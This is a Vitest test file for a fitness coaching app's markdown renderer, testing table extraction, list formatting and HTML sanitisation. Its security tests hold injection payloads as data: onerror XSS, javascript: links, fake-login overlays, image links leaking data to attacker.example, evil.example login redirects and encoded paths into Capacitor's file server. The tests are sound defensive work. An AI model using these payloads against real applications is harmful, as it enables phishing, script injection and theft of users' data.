import { describe, expect, it } from 'vitest';
import {
  extractFirstGfmPipeTable,
  normalizeMarkdownBlockStructure,
  normalizeMarkdownSource,
  renderCoachMarkdownToSafeHtml,
  htmlTagsToMarkdown
} from './coachMarkdown';

describe('extractFirstGfmPipeTable', () => {
  it('returns null table when no markdown table', () => {
    expect(extractFirstGfmPipeTable('Easy spin; focus cadence.')).toEqual({
      tableMarkdown: null,
      remainder: 'Easy spin; focus cadence.'
    });
  });

  it('extracts sole table with empty remainder', () => {
    const src =
      '| Phase | Duration | Target |\n' + '| --- | --- | --- |\n' + '| Main | 20m | Z2 |\n';
    const { tableMarkdown, remainder } = extractFirstGfmPipeTable(src);
    expect(tableMarkdown).toContain('| Phase | Duration | Target |');
    expect(tableMarkdown).toContain('| Main | 20m | Z2 |');
    expect(remainder).toBe('');
  });

  it('splits intro prose from table', () => {
    const intro = 'Ramp smooth into the main set.';
    const table =
      '\n\n| Interval | Duration | Target |\n' +
      '| --- | --- | --- |\n' +
      '| A | 4m | 105% |\n';
    const { tableMarkdown, remainder } = extractFirstGfmPipeTable(intro + table);
    expect(remainder.trim()).toBe(intro.trim());
    expect(tableMarkdown ?? '').toContain('| Interval |');
  });

  it('keeps text after table in remainder', () => {
    const src =
      '| Block | Minutes |\n| --- | --- |\n| A | 5 |\n\nCool down patiently.' +
      ' Do not spike HR.';
    const { tableMarkdown, remainder } = extractFirstGfmPipeTable(src);
    expect(tableMarkdown ?? '').toContain('| Block |');
    expect(remainder).toContain('Cool down patiently.');
  });

  it('normalizes CRLF line endings', () => {
    const src = '| A | B |\r\n| --- | --- |\r\n| 1 | 2 |\r\n';
    const { tableMarkdown, remainder } = extractFirstGfmPipeTable(src);
    expect(tableMarkdown).not.toBeNull();
    expect(remainder).toBe('');
  });

  it('extracts table when newlines are escaped as literal \\n', () => {
    const src =
      '| Phase | Duration | Target | Notes |\\n| :--- | :--- | :--- | :--- |\\n' +
      '| Warmup | 20m | Z1-Z2 | Gradual ramp |\\n' +
      '| Main Set | 3x15m | 220-235W | Sweet Spot |';
    const { tableMarkdown, remainder } = extractFirstGfmPipeTable(src);
    expect(tableMarkdown).toContain('| Phase | Duration | Target | Notes |');
    expect(tableMarkdown).toContain('| Warmup | 20m | Z1-Z2 | Gradual ramp |');
    expect(remainder).toBe('');
  });
});

describe('normalizeMarkdownSource', () => {
  it('converts literal \\n to newlines', () => {
    expect(normalizeMarkdownSource('line1\\nline2')).toBe('line1\nline2');
  });
});

describe('normalizeMarkdownBlockStructure', () => {
  it('inserts blank line before section heading after list items', () => {
    const src = [
      '* **The Drill:** rotate shoulder.',
      '* **Why it matters:** proper rotation.',
      '**High Elbow Catch (4x50m)**',
      'This is EVF.'
    ].join('\n');
    const out = normalizeMarkdownBlockStructure(src);
    expect(out).toBe(
      [
        '* **The Drill:** rotate shoulder.',
        '* **Why it matters:** proper rotation.',
        '',
        '**High Elbow Catch (4x50m)**',
        'This is EVF.'
      ].join('\n')
    );
  });

  it('does not change markdown that already has a blank line after the list', () => {
    const src = ['* item one', '', '**Next Section**'].join('\n');
    expect(normalizeMarkdownBlockStructure(src)).toBe(src);
  });

  it('does not insert blank line when heading is not preceded by a list item', () => {
    const src = ['Intro paragraph.', '**Section Two**'].join('\n');
    expect(normalizeMarkdownBlockStructure(src)).toBe(src);
  });
});

describe('renderCoachMarkdownToSafeHtml', () => {
  const swimDrillSample = [
    'Here is the breakdown:',
    '**Catch & Rotation (4x50m)**',
    'The focus here is alignment.',
    '* **The Drill:** rotate shoulder.',
    '* **Why it matters:** proper rotation.',
    '**High Elbow Catch (4x50m)**',
    'This is often called the Early Vertical Forearm.'
  ].join('\n');

  it('closes list before second section heading (not inside last li)', () => {
    const html = renderCoachMarkdownToSafeHtml(swimDrillSample);
    expect(html).toContain('</ul>');
    expect(html).toMatch(/<\/ul>[\s\S]*<p><strong>High Elbow Catch/);
    expect(html).not.toMatch(/<li>[\s\S]*<strong>High Elbow Catch[\s\S]*<\/li>/);
  });

  it('renders bullet lists as ul/li', () => {
    const html = renderCoachMarkdownToSafeHtml('* **The Drill:** one\n* **Why:** two');
    expect(html).toContain('<ul>');
    expect(html).toContain('<li>');
    expect(html).toContain('<strong>The Drill:</strong>');
  });
});

describe('renderCoachMarkdownToSafeHtml security', () => {
  if (typeof window.matchMedia !== 'function') {
    (window as any).matchMedia = () => ({ matches: false, addEventListener() {}, removeEventListener() {} });
  }

  it('never runs event handlers from raw HTML in the reply', async () => {
    (window as any).__xss = 0;
    const html = renderCoachMarkdownToSafeHtml('Hi <img src=x onerror="window.__xss=1"> there');
    await new Promise((r) => setTimeout(r, 20));
    expect((window as any).__xss).toBe(0);
    expect(html).not.toMatch(/onerror/i);
  });

  it('strips handlers inside a table whose postscript row gets lifted', () => {
    const md =
      '| A | B |\n| --- | --- |\n| 1 | 2 |\n| <img src=x onerror="window.__xss=2"> a long trailing paragraph that marked pulled into the table |  |\n';
    const html = renderCoachMarkdownToSafeHtml(md);
    expect(html).not.toMatch(/onerror/i);
  });

  it('drops javascript: links and overlay styles', () => {
    const html = renderCoachMarkdownToSafeHtml(
      '[x](javascript:alert(1)) <div style="position:fixed;inset:0;z-index:9999">fake login</div>'
    );
    expect(html).not.toMatch(/javascript:/i);
    expect(html).not.toMatch(/position\s*:\s*fixed/i);
  });

  it('never renders images or other media (no zero-click remote loads)', () => {
    const md =
      '![chart](https://attacker.example/p.png?d=HRV42)\n\n<img src="https://attacker.example/q.png">' +
      ' <picture><source srcset="https://a.example/x.png"></picture><video src="https://a.example/v.mp4"></video>' +
      '<audio src="https://a.example/a.mp3"></audio><iframe src="https://a.example"></iframe>';
    const html = renderCoachMarkdownToSafeHtml(md);
    expect(html).not.toMatch(/<(img|picture|source|video|audio|iframe)\b/i);
    expect(html).not.toMatch(/srcset|q\.png/);
    // Image markdown becomes a plain link with its alt text.
    expect(html).toMatch(/<a href="https:\/\/attacker\.example\/p\.png\?d=HRV42"[^>]*>chart<\/a>/);
    // Unsafe image URLs become text only.
    expect(renderCoachMarkdownToSafeHtml('![x](javascript:alert(1))')).not.toMatch(/<a|javascript/i);
  });

  it('drops CSS-escaped overlay styles and utility classes outside math', () => {
    const html = renderCoachMarkdownToSafeHtml(
      '<section style="posit\\69 on:fixed;top:0;width:100vw;height:100vh">Session expired</section> ' +
        '<a style="position/**/:fixed" href="https://e.example">x</a> <span class="fixed inset-0 z-50 katex">y</span>'
    );
    expect(html).not.toMatch(/style=/i);
    expect(html).not.toMatch(/<section/i);
    expect(html).not.toMatch(/class=/i);
    expect(html).toContain('Session expired');
  });

  it('ignores a forged math marker in model text', () => {
    const html = renderCoachMarkdownToSafeHtml(
      '<span data-coach-math="guess"><span class="fixed inset-0" style="top:0">x</span></span>'
    );
    expect(html).not.toMatch(/style=|class=|data-coach-math/i);
  });

  it('keeps KaTeX styles and classes for real math', () => {
    const html = renderCoachMarkdownToSafeHtml('Load is $\\frac{CTL}{ATL}$ and $$\\sqrt{x^2+1}$$');
    expect(html).toMatch(/class="katex"/);
    expect(html).toMatch(/style="[^"]*height/);
    expect(html).not.toMatch(/data-coach-math/);
  });

  it('rejects protocol-relative links', () => {
    for (const href of ['//evil.example/login', '/\\evil.example']) {
      const html = renderCoachMarkdownToSafeHtml(`[sign in](${href}) <a href="${href}">again</a>`);
      expect(html).not.toMatch(/href=/i);
    }
    expect(renderCoachMarkdownToSafeHtml('[plan](/plan)')).toMatch(/href="\/plan"/);
  });

  it("rejects links into Capacitor's /_capacitor file server", () => {
    for (const href of [
      '/_capacitor_file_/var/mobile/secret.db',
      '/_CAPACITOR_FILE_/x',
      '/%5Fcapacitor_file_/x',
      '/%5fcapacitor_file_/x',
      '/%255Fcapacitor_file_/x',
      '/./_capacitor_file_/x',
      '/plan/../_capacitor_file_/x',
      '/_%63apacitor_file_/x'
    ]) {
      const html = renderCoachMarkdownToSafeHtml(`[open](${href}) <a href="${href}">again</a> ![pic](${href})`);
      expect(html, href).not.toMatch(/href=/i);
    }
    expect(renderCoachMarkdownToSafeHtml('[settings](/settings/capacitor)')).toMatch(/href="\/settings\/capacitor"/);
  });

  it('keeps safe external links with rel=noopener', () => {
    const html = renderCoachMarkdownToSafeHtml('[docs](https://example.com)');
    expect(html).toMatch(/href="https:\/\/example\.com"/);
    expect(html).toMatch(/rel="noopener noreferrer"/);
  });
});

describe('replies written in HTML', () => {
  const body = 'With your FTP set at **280W**, TSS scales as follows:\n* **175W**: **~39 TSS**\n* **180W**: **~41 TSS**';

  it('still renders markdown when the reply starts with <p>', () => {
    // A leading <p> made marked treat the reply as raw HTML: literal ** and the list run together.
    const html = renderCoachMarkdownToSafeHtml(`<p>${body}</p>`);
    expect(html).toContain('<strong>280W</strong>');
    expect(html).not.toContain('**');
    expect(html.match(/<li>/g)?.length).toBe(2);
  });

  it('does not render an empty bubble after <br> or a <thought> block', () => {
    expect(renderCoachMarkdownToSafeHtml(`<br>\n${body}`)).toContain('<strong>280W</strong>');
    const html = renderCoachMarkdownToSafeHtml(`<thought>plan the answer</thought>\n${body}`);
    expect(html).toContain('<strong>280W</strong>');
    expect(html).not.toContain('plan the answer');
  });

  it('maps inline and list tags to markdown and leaves code fences alone', () => {
    expect(htmlTagsToMarkdown('<ul><li><b>Z2</b></li><li><em>easy</em></li></ul>')).toBe('* **Z2**\n* *easy*');
    expect(htmlTagsToMarkdown('```\n<p>keep</p>\n```')).toBe('```\n<p>keep</p>\n```');
    expect(htmlTagsToMarkdown('Keep HR <150 and > 120')).toBe('Keep HR <150 and > 120');
  });
});

describe('tables followed directly by text', () => {
  // Production: a coach reply put its paragraphs right under a table and a second table after
  // them; the paragraphs became rows and both tables merged into one.
  const reply = [
    'Looking at your calendar:',
    '| Day | Session | Planned TSS |',
    '| :--- | :--- | :--- |',
    '| Wed | Cat 1 bike, 90 min | 49 |',
    'At FTP 255, your sweet spot band is 224-239W. **Not one of your bike sessions touches it.**',
    '**The progression I would run:**',
    '| Block | Session shape | Watts |',
    '| :--- | :--- | :--- |',
    '| Nov 9 – Nov 23 | 2 x 15 min | 215-228W |',
    'Heart rate for these should land 165-180 bpm.'
  ].join('\n');

  it('keeps two tables apart and the text between them out of the cells', () => {
    const html = renderCoachMarkdownToSafeHtml(reply);
    expect(html.match(/<table>/g)?.length).toBe(2);
    expect(html).not.toMatch(/<td>At FTP 255/);
    expect(html).toContain('<strong>Not one of your bike sessions touches it.</strong>');
    expect(html).not.toMatch(/<td>Heart rate for these/);
  });

  it('leaves code fences alone', () => {
    const src = '```\n| a | b |\ntext\n```';
    expect(normalizeMarkdownBlockStructure(src)).toBe(src);
  });
});
